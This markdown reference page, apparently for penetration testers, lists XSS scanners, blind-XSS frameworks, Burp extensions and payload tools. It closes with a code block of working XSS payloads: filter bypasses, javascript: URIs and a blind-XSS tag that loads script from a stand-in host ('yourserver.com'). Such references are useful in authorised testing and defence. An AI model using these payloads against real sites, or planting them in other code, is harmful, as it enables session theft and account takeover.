# ⚡ XSS Injection Tools

## Scanners

| Tool | Description |
|------|-------------|
| **XSStrike** | Most advanced XSS scanner with context analysis |
| **dalfox** | DalFox — fast XSS scanning tool based on Golang |
| **xsscrapy** | XSS spider with high detection rate |
| **xsser** | Automatic framework to detect, exploit and report XSS |
| **XSpear** | Powerful XSS scanning and parameter analysis |
| **BruteXSS** | Find XSS vulnerabilities in web applications |
| **findom-xss** | Fast DOM-based XSS vulnerability scanner |
| **domdig** | DOM XSS scanner for Single Page Applications |
| **XSS-Radar** | Detect parameters and fuzz for XSS |
| **extended-xss-search** | Scan for different types of XSS on a URL list |
| **xssmap** | Python3-based XSS detection tool |
| **XSSCon** | Simple XSS scanner |
| **domxssscanner** | Online tool for DOM-based XSS scanning |

## Blind XSS

| Tool | Description |
|------|-------------|
| **ezXSS** | Easy blind XSS for pentesters and bug bounty hunters |
| **xsshunter** | Portable version of XSSHunter.com |
| **sleepy-puppy** | XSS Payload Management Framework |
| **bXSS** | Identify Blind XSS for bug hunters and organizations |
| **femida** | Automated blind XSS search for Burp Suite |
| **B-XSSRF** | Toolkit for Blind XSS, XXE & SSRF tracking |
| **BitBlinder** | Burp extension for blind XSS on every form/request |
| **vaya-ciego-nen** | Detect, manage and exploit Blind XSS |

## DOM & JS

| Tool | Description |
|------|-------------|
| **xssor2** | XSS'OR — Hack with JavaScript |
| **tracy** | Find all sinks and sources in a web application |
| **JSShell** | Interactive multi-user web JS shell |
| **shadow-workers** | C2 + proxy for XSS and malicious Service Workers |
| **dom-based-xss-finder** | Chrome extension for DOM-based XSS |
| **xss-flare** | XSS hunter on Cloudflare serverless workers |

## Burp Extensions

| Tool | Description |
|------|-------------|
| **xssValidator** | Burp intruder extender for XSS automation/validation |
| **rexsser** | Extract keywords from responses, test for reflected XSS |
| **xsshunter_client** | Correlated injection proxy for XSS Hunter |
| **Xss-Sql-Fuzz** | Auto-add XSS/SQL payloads to all params via Burp |

## Payloads & Utilities

| Tool | Description |
|------|-------------|
| **weaponised-XSS-payloads** | Turn alert(1) into P1 — weaponized payloads |
| **docem** | Embed XXE and XSS payloads in docx, odt, pptx |
| **xss2png** | PNG IDAT chunks XSS payload generator |
| **XSSTerminal** | Build your own XSS payload interactively |
| **XSSOauthPersistence** | Account persistence via XSS and OAuth |
| **XSSwagger** | Detect old vulnerable Swagger-UI versions |

## Quick XSS Payload Reference

```html
<!-- Basic -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

<!-- Filter bypass -->
<ScRiPt>alert(1)</ScRiPt>
<img src=x onerror="&#97;lert(1)">
"><img src=x onerror=alert(1)>
'><img src=x onerror=alert(1)>

<!-- DOM -->
javascript:alert(1)
data:text/html,<script>alert(1)</script>

<!-- Blind XSS -->
"><script src=https://yourserver.com/payload.js></script>
```
